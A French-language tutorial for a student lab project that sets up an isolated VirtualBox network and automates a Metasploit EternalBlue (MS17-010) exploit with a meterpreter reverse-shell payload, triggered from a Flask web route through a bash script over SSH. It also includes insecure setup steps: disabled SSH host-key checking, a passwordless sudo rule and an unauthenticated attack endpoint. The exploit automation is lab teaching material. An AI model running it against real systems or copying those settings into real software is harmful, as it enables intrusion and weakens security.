# Tutoriels Pratiques Détaillés - Mini-LabKeeper

Guide détaillé et pas-à-pas pour implémenter chaque composant du projet Mini-LabKeeper.

**Table des matières**:
1. [Créer un réseau Host-Only](#51-créer-un-réseau-host-only-sans-dhcp)
2. [Fixer l'IP statique sous Kali](#52-fixer-lip-statique-sous-kali)
3. [Écrire le fichier ms17_010.rc](#53-écrire-un-fichier-ms17_010rc)
4. [Route Flask /lab/attack](#54-route-flask--lab-attack)
5. [Créer et exécuter run_attack.sh](#55-créer-et-exécuter-le-script-run_attacksh)
6. [Astuces de débogage](#astuces-de-débogage)

---

## 5.1 Créer un réseau Host-Only sans DHCP

### Objectif
Créer un réseau isolé `vboxnet0` pour les VMs de laboratoire sans serveur DHCP.

### Sur Windows (PowerShell en tant qu'Admin)

```powershell
# Étape 1: Créer l'interface Host-Only
VBoxManage hostonlyif create

# Vérifier la création
VBoxManage list hostonlyifs
# Devrait afficher quelque chose comme:
# Name:            vboxnet0
# GUID:            786f6276-656e-4074-8000-0a0027000000
# DHCP:            Disabled
```

```powershell
# Étape 2: Configurer l'adresse IP
VBoxManage hostonlyif ipconfig vboxnet0 --ip 192.168.56.1 --netmask 255.255.255.0

# Vérifier la configuration
VBoxManage hostonlyif ipconfig vboxnet0
```

```powershell
# Étape 3: Désactiver DHCP (optionnel - généralement déjà disabled)
VBoxManage dhcpserver remove --netname HostInterfaceNetworking-vboxnet0
```

### Sur Linux (Ubuntu/Debian)

```bash
# Étape 1: Créer l'interface
sudo VBoxManage hostonlyif create

# Étape 2: Configurer l'IP
sudo VBoxManage hostonlyif ipconfig vboxnet0 --ip 192.168.56.1 --netmask 255.255.255.0

# Étape 3: Vérifier
VBoxManage list hostonlyifs | grep -A5 vboxnet0

# Étape 4: Tester depuis le host
ping 192.168.56.1
```

### Vérification

```bash
# Tester la connectivité
ping 192.168.56.1      # Devrait répondre

# Vérifier l'interface réseau
# Windows: ipconfig | find "192.168.56"
# Linux: ip addr show | grep 192.168.56
```

**✅ Succès**: Interface `vboxnet0` créée et configurée à `192.168.56.1/24`

---

## 5.2 Fixer l'IP statique sous Kali (NetworkManager CLI)

### Objectif
Assigner une adresse IP statique à Kali Linux (192.168.56.20) sur le réseau Host-Only.

### Étape 1: Identifier la connexion réseau

```bash
# Depuis l'intérieur de la VM Kali
sudo nmcli con show

# Affichage:
# NAME                UUID                                  TYPE      DEVICE
# Wired connection 1  xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx  ethernet  eth1
```

### Étape 2: Configurer l'IP statique

```bash
# Commande principale (remplacer "Wired connection 1" si différent)
sudo nmcli con mod "Wired connection 1" ipv4.addresses 192.168.56.20/24 ipv4.method manual

# Définir la passerelle
sudo nmcli con mod "Wired connection 1" ipv4.gateway 192.168.56.1

# Définir les serveurs DNS (optionnel)
sudo nmcli con mod "Wired connection 1" ipv4.dns "8.8.8.8 1.1.1.1"

# Appliquer la configuration
sudo nmcli con up "Wired connection 1"
```

### Étape 3: Vérifier la configuration

```bash
# Afficher la nouvelle IP
ip addr show
# Devrait afficher: inet 192.168.56.20/24 ...

# Tester la connectivité
ping 192.168.56.1           # Host
ping 192.168.56.10          # Windows10 (si lancé)

# Vérifier les routes
ip route show
```

### Alternative: Configuration statique permanente

Si vous préférez une configuration fichier (résiste aux redémarrages):

```bash
# Éditer le fichier de configuration NetworkManager
sudo nano /etc/NetworkManager/conf.d/dhcp-client.conf
# Ou créer un profil:
sudo nano /etc/NetworkManager/system-connections/Wired\ connection\ 1.nmconnection
```

Contenu recommandé:
```ini
[connection]
type=802-3-ethernet
autoconnect=yes

[ipv4]
method=manual
addresses=192.168.56.20/24;192.168.56.1
dns=8.8.8.8;1.1.1.1

[ipv6]
method=auto
```

### Étape 4: Tester manuellement

```bash
# Depuis le host
ping 192.168.56.20

# Depuis Kali
ping 192.168.56.1
ping 192.168.56.10  # Windows (si accessible)
```

**✅ Succès**: Kali a maintenant l'IP statique `192.168.56.20`

---

## 5.3 Écrire un fichier ms17_010.rc

### Objectif
Créer le script de ressource Metasploit qui automatise l'exploitation de MS17-010.

### Contenu du fichier `msf/ms17_010.rc`

```ruby
# Charger le module d'exploitation
use exploit/windows/smb/ms17_010_eternalblue

# Configuration de la cible
set RHOSTS 192.168.56.10

# Configuration du payload (shell distant)
set PAYLOAD windows/x64/meterpreter/reverse_tcp

# Configuration du listener
set LHOST 192.168.56.20
set LPORT 4444

# Exécuter l'exploit en arrière-plan (-j = job)
exploit -j
```

### Explication ligne par ligne

| Ligne | Signification |
|-------|---------------|
| `use exploit/windows/smb/ms17_010_eternalblue` | Sélectionner l'exploit EternalBlue |
| `set RHOSTS 192.168.56.10` | Cible = VM Windows10 |
| `set PAYLOAD windows/x64/meterpreter/reverse_tcp` | Type de payload (shell interactif) |
| `set LHOST 192.168.56.20` | Listener sur Kali |
| `set LPORT 4444` | Port d'écoute pour le callback |
| `exploit -j` | Lancer l'exploit en tant que job |

### Alternative: Payload avec shell simple

```ruby
# Au lieu de meterpreter complexe, utiliser un shell CMD simple
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.56.10
set PAYLOAD windows/shell/reverse_tcp
set LHOST 192.168.56.20
set LPORT 4444
exploit
```

### Test du fichier

```bash
# Depuis Kali, vérifier la syntaxe
msfconsole -r msf/ms17_010.rc --nolog

# Ou en mode interactif
msfconsole
> resource msf/ms17_010.rc
```

**✅ Succès**: Fichier `msf/ms17_010.rc` créé et syntaxe valide

---

## 5.4 Route Flask « /lab/attack »

### Implémentation dans `app.py`

```python
from flask import Flask, request, jsonify, render_template, redirect, url_for, flash
from datetime import datetime
import subprocess
import json
import os

# ... (code Flask existant)

# Route POST pour déclencher l'attaque
@app.post('/lab/attack')
def attack():
    """
    Déclenche l'exploitation automatique de MS17-010.
    
    Returns:
        JSON: {'success': bool, 'message': str, 'duration': float}
    """
    try:
        # Démarrer le chrono
        start_time = datetime.utcnow()
        
        # Exécuter le script d'attaque
        proc = subprocess.run(
            ['./scripts/run_attack.sh'],  # ou ['bash', 'scripts/run_attack.sh']
            capture_output=True,
            text=True,
            timeout=300  # 5 minutes max
        )
        
        # Calculer la durée
        end_time = datetime.utcnow()
        duration = (end_time - start_time).total_seconds()
        
        # Sauvegarder la sortie dans le fichier de log
        with open('logs/latest.txt', 'w') as f:
            f.write(f"=== MS17-010 Attack Log ===\n")
            f.write(f"Start: {start_time.isoformat()}\n")
            f.write(f"Duration: {duration:.2f}s\n")
            f.write(f"Exit Code: {proc.returncode}\n")
            f.write(f"\n--- STDOUT ---\n{proc.stdout}\n")
            f.write(f"\n--- STDERR ---\n{proc.stderr}\n")
        
        # Charger et mettre à jour le fichier de statut
        with open('status.json', 'r') as f:
            status = json.load(f)
        
        # Mettre à jour avec les résultats de l'attaque
        status['last_attack'] = {
            'date': start_time.isoformat(),
            'success': proc.returncode == 0,
            'duration': duration
        }
        
        # Sauvegarder le statut
        with open('status.json', 'w') as f:
            json.dump(status, f, indent=2)
        
        # Retourner le résultat
        return jsonify({
            'success': proc.returncode == 0,
            'message': 'Attaque terminée',
            'return_code': proc.returncode,
            'duration': duration,
            'log_file': 'logs/latest.txt'
        }), 200
        
    except subprocess.TimeoutExpired:
        return jsonify({
            'error': 'Timeout: l\'attaque a dépassé 5 minutes'
        }), 500
    except FileNotFoundError:
        return jsonify({
            'error': 'Script d\'attaque non trouvé: scripts/run_attack.sh'
        }), 404
    except Exception as e:
        return jsonify({
            'error': str(e)
        }), 500
```

### Intégration avec le formulaire HTML

```html
<!-- Dans templates/dashboard.html -->
<div class="card border-danger">
    <div class="card-header bg-danger text-white">
        <h5>⚡ Attaque MS17-010 (EternalBlue)</h5>
    </div>
    <div class="card-body">
        <form method="POST" action="/lab/attack" id="attack-form">
            <button type="submit" class="btn btn-danger btn-lg w-100">
                🎯 Lancer l'attaque
            </button>
        </form>
    </div>
</div>

<script>
document.getElementById('attack-form').addEventListener('submit', function(e) {
    if (!confirm('⚠️ Êtes-vous sûr ? Assurez-vous que Windows10 et Kali sont en cours d\'exécution.')) {
        e.preventDefault();
    }
});
</script>
```

**✅ Succès**: Route `/lab/attack` implémentée et testée

---

## 5.5 Créer et exécuter le script run_attack.sh

### Objectif
Automatiser le lancement de l'attaque EternalBlue via Flask en utilisant un seul script shell facilement maintenable.

### Étape 1: Créer le fichier

```bash
# Depuis le répertoire racine du projet
cd ~/mini-labkeeper
# ou
cd d:\Semestre\ 2\stage\mini-labkeeper

# Créer le fichier
touch scripts/run_attack.sh
# ou avec PowerShell:
New-Item -Path scripts/run_attack.sh
```

### Étape 2: Contenu complet du script

```bash
#!/bin/bash
# scripts/run_attack.sh
# Lance le scénario MS17-010 EternalBlue depuis Kali
# Utilisé comme subprocess par Flask pour automatiser l'exploitation

set -e  # Arrêter à la première erreur

# Configuration
KALI_VM="Kali"
RC_FILE="msf/ms17_010.rc"
TARGET_IP="192.168.56.10"
ATTACKER_IP="192.168.56.20"

echo "========================================"
echo "MS17-010 EternalBlue Automated Attack"
echo "========================================"
echo "[*] Start time: $(date)"
echo "[*] Target: $TARGET_IP"
echo "[*] Attacker: $ATTACKER_IP"
echo ""

# Étape 1: Vérifier que le script de ressource existe
if [ ! -f "$RC_FILE" ]; then
    echo "[ERROR] Fichier de ressource non trouvé: $RC_FILE"
    exit 1
fi

echo "[+] Fichier de ressource trouvé: $RC_FILE"

# Étape 2: Vérifier que Kali est en cours d'exécution
echo "[*] Vérification de l'état de Kali..."
if VBoxManage showvminfo "$KALI_VM" --machinereadable | grep -q "VMState=\"running\""; then
    echo "[+] Kali est déjà en cours d'exécution"
else
    echo "[!] Kali n'est pas en cours d'exécution, démarrage..."
    VBoxManage startvm "$KALI_VM" --type headless
    echo "[*] Attente du démarrage de Kali... (20 secondes)"
    sleep 20
fi

# Étape 3: Vérifier la connectivité avec le target
echo "[*] Test de connectivité avec la cible..."
if ping -c 1 -W 2 "$TARGET_IP" &> /dev/null; then
    echo "[+] Cible accessible"
else
    echo "[!] AVERTISSEMENT: La cible n'est pas accessible"
    echo "[!] Assurez-vous que Windows10 VM est en cours d'exécution"
fi

# Étape 4: Exécuter Metasploit avec SSH
echo ""
echo "[*] Lancement de Metasploit sur Kali..."
echo "[*] Commande: msfconsole -q -r $RC_FILE"
echo ""

# Attendre que SSH soit prêt
sleep 5

# SSH vers Kali et exécuter Metasploit
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=10 \
    kali@"$ATTACKER_IP" \
    "cd /root && msfconsole -q -r /root/$RC_FILE"

EXIT_CODE=$?

echo ""
echo "========================================"
echo "[*] Fin de l'attaque: $(date)"
echo "[*] Code de sortie: $EXIT_CODE"

if [ $EXIT_CODE -eq 0 ]; then
    echo "[+] SUCCÈS: Exploitation réussie ✓"
else
    echo "[-] ÉCHEC: Exploitation échouée ✗"
fi

echo "========================================"

exit $EXIT_CODE
```

### Étape 3: Rendre le script exécutable

```bash
# Sous Linux/macOS
chmod +x scripts/run_attack.sh

# Vérifier les permissions
ls -la scripts/run_attack.sh
# Devrait afficher: -rwxr-xr-x ...

# Sous Windows (PowerShell)
# Les permissions sont générées automatiquement lors du commit Git
# mais vous pouvez aussi faire:
git update-index --chmod=+x scripts/run_attack.sh
```

### Étape 4: Configuration SSH sur Kali

**Important**: Metasploit doit être accessible via SSH depuis le host

```bash
# Depuis INSIDE la VM Kali:

# 1. Installer OpenSSH-server
sudo apt update
sudo apt install -y openssh-server

# 2. Démarrer le service SSH
sudo systemctl start ssh
sudo systemctl enable ssh

# 3. Ajouter l'utilisateur kali au sudoers (si nécessaire)
echo "kali ALL=(ALL) NOPASSWD: ALL" | sudo tee -a /etc/sudoers.d/kali

# 4. Vérifier SSH fonctionne
sudo systemctl status ssh
```

### Étape 5: Test manuel pas à pas

```bash
# Test 1: Vérifier les permissions
ls -la scripts/run_attack.sh
# Devrait afficher: -rwxr-xr-x

# Test 2: Vérifier la syntaxe du script
bash -n scripts/run_attack.sh
# Aucune sortie = syntaxe correcte

# Test 3: Exécuter le script manuellement
./scripts/run_attack.sh | tee logs/manual_test.txt

# Test 4: Consulter les journaux
cat logs/manual_test.txt
# Vérifier:
# - Les messages "[+]" (succès)
# - "Code de sortie: 0" (succès)
# - "Exploitation réussie ✓"
```

### Étape 6: Intégration Flask

Le script est maintenant prêt à être utilisé par Flask:

```python
# Dans app.py
result = subprocess.run(
    ['bash', 'scripts/run_attack.sh'],
    capture_output=True,
    text=True,
    timeout=300
)

# Statut de succès
success = result.returncode == 0
```

---

## Astuces de débogage

### Déboguer le script run_attack.sh

#### 1. Activer le mode verbeux

```bash
# Au début du script, changez:
set -e

# En:
set -ex

# Cela affichera chaque commande avant son exécution
```

#### 2. Ajouter des points de contrôle intermédiaires

```bash
# Exemple: afficher le statut après chaque étape
echo "[DEBUG] Étape 1 complétée"
sleep 1
echo "[DEBUG] Étape 2 complétée"
```

#### 3. Capturer les erreurs de manière granulaire

```bash
# Au lieu de:
msfconsole -q -r "$RC_FILE"

# Faire:
if ! msfconsole -q -r "$RC_FILE"; then
    echo "[ERROR] Metasploit a échoué avec le code: $?"
    echo "[ERROR] Vérifiez:"
    echo "  - Metasploit est installé"
    echo "  - Le fichier RC existe"
    echo "  - Les permissions sont correctes"
    exit 1
fi
```

### Déboguer la connectivité SSH

```bash
# Tester SSH depuis le host
ssh -v kali@192.168.56.20 "echo 'SSH fonctionne'"

# Si l'erreur: "Connection refused"
# Vérifier sur Kali:
sudo systemctl status ssh
sudo systemctl restart ssh

# Si l'erreur: "Permission denied"
# Vérifier les clés SSH ou ajouter les credentials:
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@192.168.56.20
```

### Déboguer Metasploit

```bash
# Test manuel du MS17-010 sur Kali
cd /root
msfconsole

# Puis dans msfconsole:
> use exploit/windows/smb/ms17_010_eternalblue
> set RHOSTS 192.168.56.10
> set PAYLOAD windows/x64/meterpreter/reverse_tcp
> set LHOST 192.168.56.20
> set LPORT 4444
> check        # Vérifie la vulnérabilité
> exploit      # Lance l'exploitation
```

### Déboguer Flask

```python
# Ajouter du logging dans app.py
import logging

logger = logging.getLogger(__name__)

@app.post('/lab/attack')
def attack():
    logger.info("Début de l'attaque")
    
    try:
        result = subprocess.run(...)
        logger.info(f"Résultat: {result.returncode}")
        return jsonify(...)
    except Exception as e:
        logger.error(f"Erreur: {str(e)}", exc_info=True)
        return jsonify({'error': str(e)}), 500

# Exécuter avec logging
if __name__ == '__main__':
    logging.basicConfig(level=logging.DEBUG)
    app.run(debug=True)
```

### Variables d'environnement pour plus de verbosité

```bash
# Sur Kali, avant de lancer Metasploit:
export MSF_LOG_LEVEL=3  # 0=ERROR, 1=WARN, 2=INFO, 3=DEBUG
msfconsole -q -r ms17_010.rc

# Ou dans le script:
MSF_LOG_LEVEL=3 ssh kali@192.168.56.20 "msfconsole -q -r ms17_010.rc"
```

### Vérifier les fichiers de log système

```bash
# Sur le host
tail -f ~/.VirtualBox/VBoxLayout.log
# ou
tail -f ~/.local/share/VirtualBox/VBoxLayout.log

# Sur Kali, vérifier les logs Metasploit
~/.msf4/logs/*.log

# Vérifier l'historique SSH
~/.ssh/known_hosts
```

---

## Résumé de la mise en œuvre complète

| Étape | Composant | Statut |
|-------|-----------|--------|
| 5.1 | Réseau Host-Only | ✅ Configurer `vboxnet0` |
| 5.2 | IP statique Kali | ✅ `192.168.56.20` fixe |
| 5.3 | Fichier ms17_010.rc | ✅ Créé et validé |
| 5.4 | Route Flask /lab/attack | ✅ Implémentée en Python |
| 5.5 | Script run_attack.sh | ✅ Automatisation Bash |

**Total**: Chaîne d'automatisation complète du Flask dashboard → Exploit Metasploit

---

**Version**: 1.0  
**Date**: 2026-03-26  
**Auteur**: Feriel  
**Statut**: Guide de mise en œuvre pratique
